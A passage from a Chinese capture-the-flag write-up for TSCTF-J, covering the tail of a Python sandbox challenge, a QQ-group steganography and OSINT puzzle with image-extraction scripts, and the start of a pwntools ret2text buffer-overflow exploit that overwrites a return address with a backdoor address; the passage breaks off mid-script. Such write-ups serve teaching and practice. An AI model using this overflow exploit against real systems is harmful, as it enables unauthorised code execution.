 
"list"
:
 
list
}

 
self
.
safe_locals
 
=
 
{}

 
def
 
check_expr
(
self
,
 
node
):

 
if
 
isinstance
(
node
,
 
ast
.
Constant
):

 
return
 
isinstance
(
node
.
value
,
 
(
int
,
 
float
,
 
str
,
 
bool
,
 
type
(
None
)))

 
elif
 
isinstance
(
node
,
 
ast
.
List
):

 
return
 
all
(
self
.
check_expr
(
elt
)
 
for
 
elt
 
in
 
node
.
elts
)

 
elif
 
isinstance
(
node
,
 
ast
.
BinOp
)
 
and
 
isinstance
(
node
.
op
,
 
ast
.
Mult
):

 
return
 
self
.
check_expr
(
node
.
left
)
 
and
 
self
.
check_expr
(
node
.
right
)

 
elif
 
isinstance
(
node
,
 
ast
.
ListComp
):

 
if
 
not
 
self
.
check_expr
(
node
.
elt
):

 
return
 
False

 
for
 
gen
 
in
 
node
.
generators
:

 
if
 
not
 
isinstance
(
gen
.
target
,
 
ast
.
Name
)
 
or
 
gen
.
target
.
id
 
!=
 
"_"
:

 
return
 
False

 
if
 
not
 
(
isinstance
(
gen
.
iter
,
 
ast
.
Call
)
 
and
 
isinstance
(
gen
.
iter
.
func
,
 
ast
.
Name
)

 
and
 
gen
.
iter
.
func
.
id
 
==
 
"range"
 
and
 
all
(
self
.
check_expr
(
arg
)
 
for
 
arg
 
in
 
gen
.
iter
.
args
)):

 
return
 
False

 
for
 
cond
 
in
 
gen
.
ifs
:

 
if
 
not
 
self
.
check_expr
(
cond
):

 
return
 
False

 
return
 
True

 
elif
 
isinstance
(
node
,
 
ast
.
Call
):

 
if
 
isinstance
(
node
.
func
,
 
ast
.
Name
):

 
if
 
node
.
func
.
id
 
in
 
{
"list"
,
 
"range"
}:

 
return
 
all
(
self
.
check_expr
(
arg
)
 
for
 
arg
 
in
 
node
.
args
)

 
return
 
False

 
def
 
check_stmt
(
self
,
 
node
):

 
if
 
isinstance
(
node
,
 
ast
.
Assign
):

 
if
 
len
(
node
.
targets
)
 
!=
 
1
 
or
 
not
 
isinstance
(
node
.
targets
[
0
],
 
ast
.
Name
):

 
return
 
False

 
return
 
self
.
check_expr
(
node
.
value
)

 
elif
 
isinstance
(
node
,
 
ast
.
Expr
)
 
and
 
isinstance
(
node
.
value
,
 
ast
.
Call
):

 
call
 
=
 
node
.
value

 
if
 
isinstance
(
call
.
func
,
 
ast
.
Attribute
):

 
if
 
isinstance
(
call
.
func
.
value
,
 
ast
.
Name
)
 
and
 
call
.
func
.
attr
 
in
 
{
"append"
,
 
"extend"
}:

 
return
 
all
(
self
.
check_expr
(
arg
)
 
for
 
arg
 
in
 
call
.
args
)

 
return
 
False

 
return
 
False

 
def
 
exec
(
self
,
 
code
:
 
str
):

 
tree
 
=
 
ast
.
parse
(
code
,
 
mode
=
"exec"
)

 
for
 
node
 
in
 
tree
.
body
:

 
if
 
not
 
self
.
check_stmt
(
node
):

 
raise
 
ValueError
(
"Not allowed statements: "
 
+
 
ast
.
dump
(
node
))

 
exec
(
compile
(
tree
,
 
"<ast>"
,
 
"exec"
),
 
self
.
safe_globals
,
 
self
.
safe_locals
)

 
return
 
self
.
safe_locals

def
 
check_list_dim
(
lst
):

 
if
 
not
 
isinstance
(
lst
,
 
list
):

 
raise
 
ValueError
(
"The input must be a list"
)

 
if
 
not
 
lst
:

 
return
 
1

 
if
 
all
(
not
 
isinstance
(
x
,
 
list
)
 
for
 
x
 
in
 
lst
):

 
return
 
1

 
if
 
all
(
isinstance
(
x
,
 
list
)
 
and
 
all
(
not
 
isinstance
(
y
,
 
list
)
 
for
 
y
 
in
 
x
)
 
for
 
x
 
in
 
lst
):

 
return
 
2

 
raise
 
ValueError
(
"Only one-dimensional or two-dimensional lists are allowed and cannot be mixed"
)

def
 
count_elements
(
lst
):

 
if
 
not
 
isinstance
(
lst
,
 
list
):

 
raise
 
ValueError
(
"The input must be a list"
)

 
if
 
not
 
lst
:

 
return
 
0

 
if
 
all
(
not
 
isinstance
(
x
,
 
list
)
 
for
 
x
 
in
 
lst
):

 
return
 
len
(
lst
)

 
if
 
all
(
isinstance
(
x
,
 
list
)
 
and
 
all
(
not
 
isinstance
(
y
,
 
list
)
 
for
 
y
 
in
 
x
)
 
for
 
x
 
in
 
lst
):

 
return
 
sum
(
len
(
x
)
 
for
 
x
 
in
 
lst
)

 
raise
 
ValueError
(
"Only one-dimensional or two-dimensional lists are allowed and cannot be mixed"
)

def
 
get_input
(
dim
):

 
conn
.
sendall
(
b
">> "
)

 
code
 
=
 
conn
.
recv
(
4096
)
.
decode
()
.
strip
()

 
if
 
not
 
code
.
startswith
(
"lst"
):

 
raise
 
ValueError
(
"The code must start with 'lst'"
)

 
executor
 
=
 
SafeListExec
()

 
local_vars
 
=
 
executor
.
exec
(
code
)

 
if
 
"lst"
 
not
 
in
 
local_vars
:

 
raise
 
ValueError
(
"The variable 'lst' must be defined in the code"
)

 
lst
 
=
 
local_vars
[
"lst"
]

 
assert
 
check_list_dim
(
lst
)
 
==
 
dim
,
 
"Dimension does not meet the requirements"

 
return
 
lst

def
 
challenge_one
():

 
lst_a
 
=
 
get_input
(
1
)

 
length
 
=
 
count_elements
(
lst_a
)

 
if
 
not
 
getsizeof
(
lst_a
)
 
==
 
96
:

 
exit
(
1
)

 
lst_b
 
=
 
get_input
(
1
)

 
len_b
 
=
 
count_elements
(
lst_b
)

 
if
 
len_b
 
!=
 
length
 
or
 
(
not
 
getsizeof
(
lst_b
)
 
==
 
104
):

 
exit
(
1
)

 
lst_c
 
=
 
get_input
(
1
)

 
len_c
 
=
 
count_elements
(
lst_c
)

 
if
 
len_c
 
!=
 
length
 
or
 
(
not
 
getsizeof
(
lst_c
)
 
==
 
120
):

 
exit
(
1
)

 
conn
.
sendall
(
b
"Challenge 1 passed!
\n
"
)

def
 
challenge_two
():

 
lst_a
 
=
 
get_input
(
2
)

 
length
 
=
 
count_elements
(
lst_a
)

 
if
 
not
 
getsizeof
(
lst_a
)
 
==
 
64
:

 
exit
(
1
)

 
lst_b
 
=
 
get_input
(
2
)

 
len_b
 
=
 
count_elements
(
lst_b
)

 
if
 
len_b
 
!=
 
length
 
or
 
(
not
 
getsizeof
(
lst_b
)
 
==
 
96
):

 
exit
(
1
)

 
lst_c
 
=
 
get_input
(
2
)

 
len_c
 
=
 
count_elements
(
lst_c
)

 
if
 
len_c
 
!=
 
length
 
or
 
(
not
 
getsizeof
(
lst_c
)
 
==
 
120
):

 
exit
(
1
)

 
conn
.
sendall
(
b
"Challenge 2 passed!
\n
"
)

try
:

 
challenge_one
()

 
challenge_two
()

except
 
(
ValueError
,
 
AssertionError
)
 
as
 
e
:

 
conn
.
sendall
(
f
"
{
e
}
"
.
encode
())

 
conn
.
close
()

 
server
.
close
()

 
exit
(
1
)

flag
 
=
 
open
(
"/flag"
,
 
"r"
,
 
encoding
=
"utf-8"
)
.
read
()
.
strip
()

conn
.
sendall
(
f
"Congratulations! Here is your flag: 
{
flag
}
\n
"
.
encode
())

conn
.
close
()

server
.
close
()
```

分析下代码，发现题目的意思就是在通过题目安全检测的前提下，

分别生成三个元素个数相同，但是所占内存空间大小不同的一维和二维列表

参考链接：https://github.com/python/cpython/blob/0fb18b02c8ad56299d6a2910be0bab8ad601ef24/Objects/listobject.c

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14
```

| from sys import getsizeof # Challenge 1 lst = [ 0 ] * 5 # 96 lst = list ( range ( 5 )) # 104 lst = [ 0 for _ in range ( 5 )] # 120 # Challenge 2 lst = [[ 0 ] * 6 ] # 64 lst = [[ 0 ] * 6 , [], [], [],[]] # 96 lst = [[ 0 , 0 , 0 ], [ 0 , 0 , 0 ]]; lst . append ([]) # 120 print ( lst ) print ( getsizeof ( lst )) |

```
from
 
sys
 
import
 
getsizeof

# Challenge 1

lst
 
=
 
[
0
]
 
*
 
5
 
# 96

lst
 
=
 
list
(
range
(
5
))
 
# 104

lst
 
=
 
[
0
 
for
 
_
 
in
 
range
(
5
)]
 
# 120

# Challenge 2

lst
 
=
 
[[
0
]
*
6
]
 
# 64

lst
 
=
 
[[
0
]
*
6
,
 
[],
 
[],
 
[],[]]
 
# 96

lst
 
=
 
[[
0
,
0
,
0
],
 
[
0
,
0
,
0
]];
lst
.
append
([])
 
# 120

print
(
lst
)

print
(
getsizeof
(
lst
))
```

### 题目名称 QQGroup

题面信息如下:

How to join a QQ group?By Searching?Or not! I and D is useful! Flag matches the following regular expression:^TSCTF-J{[a-zA-Z0-9_#!]+}$

How to join a QQ group?By Searching?Or not! I and D is useful!

Flag matches the following regular expression:^TSCTF-J{[a-zA-Z0-9_#!]+}$

根据题面提示先异或一下 I 和 D，可以得到一张字节顺序被修改过的 PNG 图片

写个脚本还原一下

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14
```

| def reverse_8bytes ( data ): with open ( "download.dat" , 'rb' ) as f : data = f . read () reversed_blocks = [] for i in range ( 0 , len ( data ), 8 ): block = data [ i : i + 8 ] reversed_block = block [:: - 1 ] # reverse the 8-byte block reversed_blocks . append ( reversed_block ) res = b '' . join ( reversed_blocks ) # print(res[:100]) with open ( "output.png" , 'wb' ) as f : f . write ( res ) |

```
def
 
reverse_8bytes
(
data
):

 
with
 
open
(
"download.dat"
,
'rb'
)
 
as
 
f
:

 
data
 
=
 
f
.
read
()

 

 
reversed_blocks
 
=
 
[]

 
for
 
i
 
in
 
range
(
0
,
 
len
(
data
),
 
8
):

 
block
 
=
 
data
[
i
:
i
+
8
]

 
reversed_block
 
=
 
block
[::
-
1
]
 
# reverse the 8-byte block

 
reversed_blocks
.
append
(
reversed_block
)

 

 
res
 
=
 
b
''
.
join
(
reversed_blocks
)

 
# print(res[:100])

 
with
 
open
(
"output.png"
,
'wb'
)
 
as
 
f
:

 
f
.
write
(
res
)
```

还原后可以得到下图

图片看起来有点暗，放大后发现是一明一暗的像素交错的

这其实是一种图片隐写： 光棱坦克

如果没听说过也没关系，自己手搓个脚本交错提取出像素点也行

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 96 97 98 99 100 101 102 103 104 105 106 107 108 109 110 111 112 113 114 115 116 117 118 119 120 121 122 123 124 125 126 127 128 129 130 131 132 133 134 135 136 137 138 139 140 141 142 143 144 145 146 147 148 149 150 151 152 153 154 155 156 157 158 159 160 161 162 163 164 165 166 167 168 169 170 171 172 173 174 175 176 177 178 179 180 181 182 183 184 185 186 187 188 189 190 191 192 193 194 195 196 197 198 199 200 201 202 203 204 205 206 207 208 209 210 211 212 213 214 215 216 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

 10

 11

 12

 13

 14

 15

 16

 17

 18

 19

 20

 21

 22

 23

 24

 25

 26

 27

 28

 29

 30

 31

 32

 33

 34

 35

 36

 37

 38

 39

 40

 41

 42

 43

 44

 45

 46

 47

 48

 49

 50

 51

 52

 53

 54

 55

 56

 57

 58

 59

 60

 61

 62

 63

 64

 65

 66

 67

 68

 69

 70

 71

 72

 73

 74

 75

 76

 77

 78

 79

 80

 81

 82

 83

 84

 85

 86

 87

 88

 89

 90

 91

 92

 93

 94

 95

 96

 97

 98

 99

100

101

102

103

104

105

106

107

108

109

110

111

112

113

114

115

116

117

118

119

120

121

122

123

124

125

126

127

128

129

130

131

132

133

134

135

136

137

138

139

140

141

142

143

144

145

146

147

148

149

150

151

152

153

154

155

156

157

158

159

160

161

162

163

164

165

166

167

168

169

170

171

172

173

174

175

176

177

178

179

180

181

182

183

184

185

186

187

188

189

190

191

192

193

194

195

196

197

198

199

200

201

202

203

204

205

206

207

208

209

210

211

212

213

214

215

216
```

| from PIL import Image import itertools from pathlib import Path import posixpath import sys def detect_stripe_modulus ( img : Image . Image , max_modulus = 6 , threshold = 0.4 ): img = img . convert ( "L" ) pixels = img . load () height , width = img . size best_score = 0 best_mod = 2 best_xoff = 1 for xoff in range ( 1 , max_modulus + 1 ): for x_mod in range ( 2 , max_modulus + 1 ): score = 0 total = 0 for y in range ( 0 , height , 6 ): for x in range ( 0 , width , 9 ): if ( x + y * xoff ) % ( x_mod ) == 0 : if pixels [ y , x ] / 255 < threshold : score += 1 total += 1 else : if pixels [ y , x ] / 255 >= threshold : score += 1 total += 1 match_ratio = score / total print ( xoff , x_mod , "match_ratio" , score , match_ratio ) if match_ratio > best_score : best_score = match_ratio best_mod = x_mod best_xoff = xoff if match_ratio == 1 : break return best_mod , best_xoff def get_circle_pixels ( center_x , center_y , r , max_x , max_y ): """ 使用中点圆算法生成圆环上的所有整数坐标点（去重） 返回: set of (x, y) 整数坐标 """ points = set () x = 0 y = int ( r + 0.5 ) p = 1 - y def add_symmetric_points ( cx , cy , x , y ): """添加8个对称点""" points . add (( cx + x , cy + y )) points . add (( cx - x , cy + y )) points . add (( cx + x , cy - y )) points . add (( cx - x , cy - y )) points . add (( cx + y , cy + x )) points . add (( cx - y , cy + x )) points . add (( cx + y , cy - x )) points . add (( cx - y , cy - x )) add_symmetric_points ( center_x , center_y , x , y ) while x < y : x += 1 if p < 0 : p += 2 * x + 1 else : y -= 1 p += 2 * ( x - y ) + 1 add_symmetric_points ( center_x , center_y , x , y ) return set ([ p for p in points if 0 <= p [ 0 ] < max_x and 0 <= p [ 1 ] < max_y ]) def extract_both_images ( p , xoff = None , xmod = None ): path = Path ( p ) ori = Image . open ( path ) # 确保图像是RGBA模式 if ori . mode != 'RGBA' : ori = ori . convert ( 'RGBA' ) # 创建里图和表图的画布 inner_image = Image . new ( 'RGBA' , ori . size ) outer_image = Image . new ( 'RGBA' , ori . size ) inner_pixels = inner_image . load () outer_pixels = outer_image . load () print ( xoff , xmod ) if xmod is None or xoff is None : xmod , xoff = detect_stripe_modulus ( ori ) print ( "检测到的参数:" , xoff , xmod , ori . size ) # === 提取里图 === print ( "正在提取里图..." ) lmax = 0 # 第一遍：计算里图的最大RGB值 for y , x in itertools . product ( * [ range ( r ) for r in ori . size [:: - 1 ]]): if not ( x + y * xoff ) % ( xmod ) == 0 : continue r , g , b , a = ori . getpixel (( x , y )) lmax = max ( r , g , b , lmax ) amp = 255 / lmax if lmax > 0 else 1 print ( f "里图最大亮度: { lmax } , 放大系数: { amp } " ) # 第二遍：增强里图的采样点 for y , x in itertools . product ( * [ range ( r ) for r in ori . size [:: - 1 ]]): if not ( x + y * xoff ) % ( xmod ) == 0 : continue r , g , b , a = ori . getpixel (( x , y )) r = int ( min ( r * amp , 255 )) g = int ( min ( g * amp , 255 )) b = int ( min ( b * amp , 255 )) inner_pixels [ x , y ] = ( r , g , b , a ) # 第三遍：填充里图的非采样点 for y , x in itertools . product ( * [ range ( r ) for r in ori . size [:: - 1 ]]): if ( x + y * xoff ) % ( xmod ) == 0 : continue n = 0 r , g , b , a = ( 0 , 0 , 0 , 0 ) radius = 1 while n == 0 : for rx , ry in get_circle_pixels ( x , y , radius , ori . size [ 0 ], ori . size [ 1 ]): if not ( rx + ry * xoff ) % ( xmod ) == 0 : continue rr , gg , bb , aa = inner_image . getpixel (( rx , ry )) r += rr g += gg b += bb a += aa n += 1 radius += 1 if n > 0 : inner_pixels [ x , y ] = ( r // n , g // n , b // n , a // n ) else : inner_pixels [ x , y ] = ori . getpixel (( x , y )) # === 提取表图 === print ( "正在提取表图..." ) # 表图就是去除里图增强效果后的原始图像 # 但对于条纹位置的像素，我们需要恢复其原始外观 for y , x in itertools . product ( * [ range ( r ) for r in ori . size [:: - 1 ]]): r , g , b , a = ori . getpixel (( x , y )) # 如果是条纹位置，可能需要调整以显示表图的完整外观 # 这里我们直接使用原始像素值，但可以做一些调整让表图更清晰 if ( x + y * xoff ) % ( xmod ) == 0 : # 条纹位置：稍微增强对比度让表图更明显 factor = 1.2 r = int ( min ( r * factor , 255 )) g = int ( min ( g * factor , 255 )) b = int ( min ( b * factor , 255 )) outer_pixels [ x , y ] = ( r , g , b , a ) # 保存图像 base_name = posixpath . splitext ( path . name )[ 0 ] inner_image . save ( path . parent / f " { base_name } _inner.png" ) outer_image . save ( path . parent / f " { base_name } _outer.png" ) print ( f "提取完成！" ) print ( f "里图保存为: { base_name } _inner.png" ) print ( f "表图保存为: { base_name } _outer.png" ) return inner_image , outer_image def create_comparison_image ( inner , outer ): """创建对比图像，左右显示里图和表图""" width = inner . size [ 0 ] * 2 height = inner . size [ 1 ] comparison = Image . new ( 'RGBA' , ( width , height )) # 左边放里图，右边放表图 comparison . paste ( inner , ( 0 , 0 )) comparison . paste ( outer , ( inner . size [ 0 ], 0 )) return comparison if __name__ == "__main__" : # 直接处理output.png文件 input_file = "output.png" if Path ( input_file ) . exists (): print ( f "正在处理 { input_file } ..." ) if len ( sys . argv ) == 3 : # 如果提供了参数：python script.py x_offset x_modulus inner , outer = extract_both_images ( input_file , int ( sys . argv [ 1 ]), int ( sys . argv [ 2 ])) else : # 自动检测模式 inner , outer = extract_both_images ( input_file ) # 创建对比图 comparison = create_comparison_image ( inner , outer ) comparison . save ( "comparison.png" ) print ( f "对比图保存为: comparison.png" ) else : print ( f "错误：找不到文件 { input_file } " ) print ( "请确保output.png存在于当前目录" ) |

```
from
 
PIL
 
import
 
Image

import
 
itertools

from
 
pathlib
 
import
 
Path

import
 
posixpath

import
 
sys

def
 
detect_stripe_modulus
(
img
:
 
Image
.
Image
,
 
max_modulus
=
6
,
 
threshold
=
0.4
):

 
img
 
=
 
img
.
convert
(
"L"
)

 
pixels
 
=
 
img
.
load
()

 
height
,
 
width
 
=
 
img
.
size

 
best_score
 
=
 
0

 
best_mod
 
=
 
2

 
best_xoff
 
=
 
1

 
for
 
xoff
 
in
 
range
(
1
,
 
max_modulus
 
+
 
1
):

 
for
 
x_mod
 
in
 
range
(
2
,
 
max_modulus
 
+
 
1
):

 
score
 
=
 
0

 
total
 
=
 
0

 
for
 
y
 
in
 
range
(
0
,
 
height
,
 
6
):

 
for
 
x
 
in
 
range
(
0
,
 
width
,
 
9
):

 
if
 
(
x
 
+
 
y
 
*
 
xoff
)
 
%
 
(
x_mod
)
 
==
 
0
:

 
if
 
pixels
[
y
,
 
x
]
 
/
 
255
 
<
 
threshold
:

 
score
 
+=
 
1

 
total
 
+=
 
1

 
else
:

 
if
 
pixels
[
y
,
 
x
]
 
/
 
255
 
>=
 
threshold
:

 
score
 
+=
 
1

 
total
 
+=
 
1

 
match_ratio
 
=
 
score
 
/
 
total

 
print
(
xoff
,
 
x_mod
,
 
"match_ratio"
,
 
score
,
 
match_ratio
)

 
if
 
match_ratio
 
>
 
best_score
:

 
best_score
 
=
 
match_ratio

 
best_mod
 
=
 
x_mod

 
best_xoff
 
=
 
xoff

 
if
 
match_ratio
 
==
 
1
:

 
break

 
return
 
best_mod
,
 
best_xoff

def
 
get_circle_pixels
(
center_x
,
 
center_y
,
 
r
,
 
max_x
,
 
max_y
):

 
"""

 使用中点圆算法生成圆环上的所有整数坐标点（去重）

 返回: set of (x, y) 整数坐标

 """

 
points
 
=
 
set
()

 
x
 
=
 
0

 
y
 
=
 
int
(
r
 
+
 
0.5
)

 
p
 
=
 
1
 
-
 
y

 
def
 
add_symmetric_points
(
cx
,
 
cy
,
 
x
,
 
y
):

 
"""添加8个对称点"""

 
points
.
add
((
cx
 
+
 
x
,
 
cy
 
+
 
y
))

 
points
.
add
((
cx
 
-
 
x
,
 
cy
 
+
 
y
))

 
points
.
add
((
cx
 
+
 
x
,
 
cy
 
-
 
y
))

 
points
.
add
((
cx
 
-
 
x
,
 
cy
 
-
 
y
))

 
points
.
add
((
cx
 
+
 
y
,
 
cy
 
+
 
x
))

 
points
.
add
((
cx
 
-
 
y
,
 
cy
 
+
 
x
))

 
points
.
add
((
cx
 
+
 
y
,
 
cy
 
-
 
x
))

 
points
.
add
((
cx
 
-
 
y
,
 
cy
 
-
 
x
))

 
add_symmetric_points
(
center_x
,
 
center_y
,
 
x
,
 
y
)

 
while
 
x
 
<
 
y
:

 
x
 
+=
 
1

 
if
 
p
 
<
 
0
:

 
p
 
+=
 
2
 
*
 
x
 
+
 
1

 
else
:

 
y
 
-=
 
1

 
p
 
+=
 
2
 
*
 
(
x
 
-
 
y
)
 
+
 
1

 
add_symmetric_points
(
center_x
,
 
center_y
,
 
x
,
 
y
)

 
return
 
set
([
p
 
for
 
p
 
in
 
points
 
if
 
0
 
<=
 
p
[
0
]
 
<
 
max_x
 
and
 
0
 
<=
 
p
[
1
]
 
<
 
max_y
])

def
 
extract_both_images
(
p
,
 
xoff
=
None
,
 
xmod
=
None
):

 
path
 
=
 
Path
(
p
)

 
ori
 
=
 
Image
.
open
(
path
)

 

 
# 确保图像是RGBA模式

 
if
 
ori
.
mode
 
!=
 
'RGBA'
:

 
ori
 
=
 
ori
.
convert
(
'RGBA'
)

 

 
# 创建里图和表图的画布

 
inner_image
 
=
 
Image
.
new
(
'RGBA'
,
 
ori
.
size
)

 
outer_image
 
=
 
Image
.
new
(
'RGBA'
,
 
ori
.
size
)

 

 
inner_pixels
 
=
 
inner_image
.
load
()

 
outer_pixels
 
=
 
outer_image
.
load
()

 

 
print
(
xoff
,
 
xmod
)

 

 
if
 
xmod
 
is
 
None
 
or
 
xoff
 
is
 
None
:

 
xmod
,
 
xoff
 
=
 
detect_stripe_modulus
(
ori
)

 

 
print
(
"检测到的参数:"
,
 
xoff
,
 
xmod
,
 
ori
.
size
)

 

 
# === 提取里图 ===

 
print
(
"正在提取里图..."
)

 
lmax
 
=
 
0

 

 
# 第一遍：计算里图的最大RGB值

 
for
 
y
,
 
x
 
in
 
itertools
.
product
(
*
[
range
(
r
)
 
for
 
r
 
in
 
ori
.
size
[::
-
1
]]):

 
if
 
not
 
(
x
 
+
 
y
 
*
 
xoff
)
 
%
 
(
xmod
)
 
==
 
0
:

 
continue

 
r
,
 
g
,
 
b
,
 
a
 
=
 
ori
.
getpixel
((
x
,
 
y
))

 
lmax
 
=
 
max
(
r
,
 
g
,
 
b
,
 
lmax
)

 

 
amp
 
=
 
255
 
/
 
lmax
 
if
 
lmax
 
>
 
0
 
else
 
1

 
print
(
f
"里图最大亮度: 
{
lmax
}
, 放大系数: 
{
amp
}
"
)

 
# 第二遍：增强里图的采样点

 
for
 
y
,
 
x
 
in
 
itertools
.
product
(
*
[
range
(
r
)
 
for
 
r
 
in
 
ori
.
size
[::
-
1
]]):

 
if
 
not
 
(
x
 
+
 
y
 
*
 
xoff
)
 
%
 
(
xmod
)
 
==
 
0
:

 
continue

 
r
,
 
g
,
 
b
,
 
a
 
=
 
ori
.
getpixel
((
x
,
 
y
))

 
r
 
=
 
int
(
min
(
r
 
*
 
amp
,
 
255
))

 
g
 
=
 
int
(
min
(
g
 
*
 
amp
,
 
255
))

 
b
 
=
 
int
(
min
(
b
 
*
 
amp
,
 
255
))

 
inner_pixels
[
x
,
 
y
]
 
=
 
(
r
,
 
g
,
 
b
,
 
a
)

 
# 第三遍：填充里图的非采样点

 
for
 
y
,
 
x
 
in
 
itertools
.
product
(
*
[
range
(
r
)
 
for
 
r
 
in
 
ori
.
size
[::
-
1
]]):

 
if
 
(
x
 
+
 
y
 
*
 
xoff
)
 
%
 
(
xmod
)
 
==
 
0
:

 
continue

 

 
n
 
=
 
0

 
r
,
 
g
,
 
b
,
 
a
 
=
 
(
0
,
 
0
,
 
0
,
 
0
)

 
radius
 
=
 
1

 
while
 
n
 
==
 
0
:

 
for
 
rx
,
 
ry
 
in
 
get_circle_pixels
(
x
,
 
y
,
 
radius
,
 
ori
.
size
[
0
],
 
ori
.
size
[
1
]):

 
if
 
not
 
(
rx
 
+
 
ry
 
*
 
xoff
)
 
%
 
(
xmod
)
 
==
 
0
:

 
continue

 
rr
,
 
gg
,
 
bb
,
 
aa
 
=
 
inner_image
.
getpixel
((
rx
,
 
ry
))

 
r
 
+=
 
rr

 
g
 
+=
 
gg

 
b
 
+=
 
bb

 
a
 
+=
 
aa

 
n
 
+=
 
1

 
radius
 
+=
 
1

 

 
if
 
n
 
>
 
0
:

 
inner_pixels
[
x
,
 
y
]
 
=
 
(
r
 
//
 
n
,
 
g
 
//
 
n
,
 
b
 
//
 
n
,
 
a
 
//
 
n
)

 
else
:

 
inner_pixels
[
x
,
 
y
]
 
=
 
ori
.
getpixel
((
x
,
 
y
))

 
# === 提取表图 ===

 
print
(
"正在提取表图..."
)

 

 
# 表图就是去除里图增强效果后的原始图像

 
# 但对于条纹位置的像素，我们需要恢复其原始外观

 

 
for
 
y
,
 
x
 
in
 
itertools
.
product
(
*
[
range
(
r
)
 
for
 
r
 
in
 
ori
.
size
[::
-
1
]]):

 
r
,
 
g
,
 
b
,
 
a
 
=
 
ori
.
getpixel
((
x
,
 
y
))

 

 
# 如果是条纹位置，可能需要调整以显示表图的完整外观

 
# 这里我们直接使用原始像素值，但可以做一些调整让表图更清晰

 
if
 
(
x
 
+
 
y
 
*
 
xoff
)
 
%
 
(
xmod
)
 
==
 
0
:

 
# 条纹位置：稍微增强对比度让表图更明显

 
factor
 
=
 
1.2

 
r
 
=
 
int
(
min
(
r
 
*
 
factor
,
 
255
))

 
g
 
=
 
int
(
min
(
g
 
*
 
factor
,
 
255
))

 
b
 
=
 
int
(
min
(
b
 
*
 
factor
,
 
255
))

 

 
outer_pixels
[
x
,
 
y
]
 
=
 
(
r
,
 
g
,
 
b
,
 
a
)

 
# 保存图像

 
base_name
 
=
 
posixpath
.
splitext
(
path
.
name
)[
0
]

 
inner_image
.
save
(
path
.
parent
 
/
 
f
"
{
base_name
}
_inner.png"
)

 
outer_image
.
save
(
path
.
parent
 
/
 
f
"
{
base_name
}
_outer.png"
)

 

 
print
(
f
"提取完成！"
)

 
print
(
f
"里图保存为: 
{
base_name
}
_inner.png"
)

 
print
(
f
"表图保存为: 
{
base_name
}
_outer.png"
)

 

 
return
 
inner_image
,
 
outer_image

def
 
create_comparison_image
(
inner
,
 
outer
):

 
"""创建对比图像，左右显示里图和表图"""

 
width
 
=
 
inner
.
size
[
0
]
 
*
 
2

 
height
 
=
 
inner
.
size
[
1
]

 

 
comparison
 
=
 
Image
.
new
(
'RGBA'
,
 
(
width
,
 
height
))

 

 
# 左边放里图，右边放表图

 
comparison
.
paste
(
inner
,
 
(
0
,
 
0
))

 
comparison
.
paste
(
outer
,
 
(
inner
.
size
[
0
],
 
0
))

 

 
return
 
comparison

if
 
__name__
 
==
 
"__main__"
:

 
# 直接处理output.png文件

 
input_file
 
=
 
"output.png"

 

 
if
 
Path
(
input_file
)
.
exists
():

 
print
(
f
"正在处理 
{
input_file
}
..."
)

 
if
 
len
(
sys
.
argv
)
 
==
 
3
:

 
# 如果提供了参数：python script.py x_offset x_modulus

 
inner
,
 
outer
 
=
 
extract_both_images
(
input_file
,
 
int
(
sys
.
argv
[
1
]),
 
int
(
sys
.
argv
[
2
]))

 
else
:

 
# 自动检测模式

 
inner
,
 
outer
 
=
 
extract_both_images
(
input_file
)

 

 
# 创建对比图

 
comparison
 
=
 
create_comparison_image
(
inner
,
 
outer
)

 
comparison
.
save
(
"comparison.png"
)

 
print
(
f
"对比图保存为: comparison.png"
)

 

 
else
:

 
print
(
f
"错误：找不到文件 
{
input_file
}
"
)

 
print
(
"请确保output.png存在于当前目录"
)
```

提取出来后可以得到下面这两张图片，分别是表图和里图

| |

| |

仔细看会发现里图里的QQ群的群号和表图是不一样的，而且隐藏了群聊名称

QQ 上搜索 1060905286 会发现搜不到这个群，猜测是群主关闭了通过群号和关键字搜索

后续需要我们加群获得进一步的信息，不能通过搜索群号加群，这里提供另外两种方法

第一种就是参考 这篇文章 ，利用移动端跳转的API，跳转到加群页面

mqqapi://card/show_pslcard?src_type=internal&version=1&card_type=group&uin=1060905286

mqqapi://card/show_pslcard?src_type=internal&version=1&card_type=group&uin=1060905286

第二种就是参考 这篇博客 ，修复二维码后扫码加群

发现加群需要正确回答问题，于是这一步才到 OSINT 社工的部分

通过社工找到 出题人的博客 ，点击 新生常见问题解答 这篇文章，可以发现招新赛跳转的链接是有问题的

提示了我们一个 Github Commit 的 hash

因此我们可以直接在 Github 上搜这个 hash

可以定位到具体的仓库，最后在 URL 中的 commit 后跟上这个 hash 值即可得到群问题的答案： ‬‌‌‌‌‍‬‍‍u_answer_here

直接复制这个答案加群会发现回答错误，仔细数了一下字数发现不太对

原来是藏了零宽，手动输入答案 (13字符) 后即可成功加入群聊

加入群聊后查看群公告即可得到最后的 flag： TSCTF-J{f4k3_fl4g_f1nd_4n0nth3r_pl5!!!}

## Pwn

### 题目名称 ret

ret2text，直接给了后门

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14
```

| from pwn import * context . arch = 'amd64' context . log_level = 'info' p = remote ( '127.0.0.1' , 61515 ) # 如果是远程题目 backdoor_addr = 0x0400676 offset = 16 + 8 payload = b 'A' * offset # 填充缓冲区 + rbp payload += p64 ( backdoor_addr ) # 覆盖返回地址为 backdoor p . sendlineafter ( b "Just a simple sign-in!" , payload ) p . interactive () |

```
from
 
pwn
 
import
 
*

context
.
arch
 
=
 
'amd64'

context
.
log_level
 
=
 
'info'

p
 
=
 
remote
(
'127.0.0.1'
,
 
61515
)
 
# 如果是远程题目

backdoor_addr
 
=
 
0x0400676

offset
 
=
 
16
 
+
 
8

payload
 
=
 
b
'A'
 
*
 
offset
 
# 填充缓冲区 + rbp

payload
 
+=
 
p64
(
backdoor_addr
)
 
